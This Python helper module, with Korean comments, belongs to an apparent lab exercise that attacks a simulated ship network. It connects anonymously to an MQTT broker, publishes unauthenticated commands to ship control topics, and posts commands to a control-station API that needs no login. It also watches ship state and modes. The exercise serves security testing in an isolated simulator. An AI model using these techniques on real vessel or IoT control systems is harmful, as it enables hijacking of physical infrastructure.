"""
공격 모듈 공통 도우미 (PART C · 관제·명령 계층 · 지현진)
--------------------------------------------------------
브로커/ROC 주소, MQTT 익명 접속, 명령 발행, 상태 조회, 거리 계산을 모아 둔다.
각 c_*.py 는 이걸 import 해서 공격 한 번(run_once)을 구성한다.

대상은 전부 우리 시뮬레이터(docker shipnet) 안의 컨테이너다.
브로커는 호스트로 노출돼 있지 않으므로, 이 공격 모듈도 shipnet 위의
attacker 컨테이너에서 돌린다:  docker compose run --rm attacker python attacker/<스크립트>
"""
import os
import json
import math
import time
import urllib.request

import paho.mqtt.client as mqtt

BROKER_HOST = os.environ.get("BROKER_HOST", "broker")
BROKER_PORT = int(os.environ.get("BROKER_PORT", "1883"))
ROC_BASE = os.environ.get("ROC_BASE", "http://roc:8080")

EARTH_R = 6371000.0


def haversine_m(lat1, lon1, lat2, lon2):
    p1, p2 = math.radians(lat1), math.radians(lat2)
    dp = p2 - p1
    dl = math.radians(lon2 - lon1)
    a = math.sin(dp / 2) ** 2 + math.cos(p1) * math.cos(p2) * math.sin(dl / 2) ** 2
    return 2 * EARTH_R * math.asin(math.sqrt(a))


# ---------------- MQTT (③ ⑤: 브로커에 직접) ----------------
def mqtt_connect(client_id="attacker-c"):
    """브로커에 익명으로 접속한다. allow_anonymous true 라서 자격증명이 필요 없다 — 이것이 취약점."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=client_id)
    c.connect(BROKER_HOST, BROKER_PORT, 60)
    c.loop_start()
    return c


def publish_command(client, ship_id, payload):
    """ship/<id>/command 토픽에 명령을 발행한다. 제어기는 출처를 검증하지 않는다."""
    client.publish(f"ship/{ship_id}/command", json.dumps(payload))


# ---------------- ROC HTTP (⑦: 관제 API에 직접) ----------------
def get_state(timeout=3.0):
    """ROC /api/state 를 읽어 {ship_id: 상태dict} 로 돌려준다."""
    url = ROC_BASE.rstrip("/") + "/api/state"
    with urllib.request.urlopen(url, timeout=timeout) as r:
        data = json.loads(r.read().decode())
    return {s["ship_id"]: s for s in data.get("ships", [])}


def roc_post_command(payload, timeout=3.0):
    """ROC /api/command 에 로그인 없이 POST 한다. (⑦ 관제국 침해) → (HTTP상태, 응답dict)"""
    url = ROC_BASE.rstrip("/") + "/api/command"
    body = json.dumps(payload).encode()
    req = urllib.request.Request(
        url, data=body, headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status, json.loads(r.read().decode())


# ---------------- 관찰(측정) 도우미 ----------------
def snapshot(ship_id):
    """해당 배의 현재 상태 1회 조회 (없으면 None)."""
    return get_state().get(ship_id)


def wait_states(ship_ids, seconds, interval=1.0):
    """seconds 동안 여러 배를 함께 지켜보며 모드 변화를 찍고, 마지막 상태들을 돌려준다."""
    end = time.time() + seconds
    last = {}
    last_mode = {}
    while time.time() < end:
        state = get_state()
        for sid in ship_ids:
            st = state.get(sid)
            if not st:
                continue
            last[sid] = st
            if st.get("mode") != last_mode.get(sid):
                print(f"    [{sid}] mode={st.get('mode')} src={st.get('cmd_source')} "
                      f"pos=({st.get('lat')},{st.get('lon')})", flush=True)
                last_mode[sid] = st.get("mode")
        time.sleep(interval)
    return last
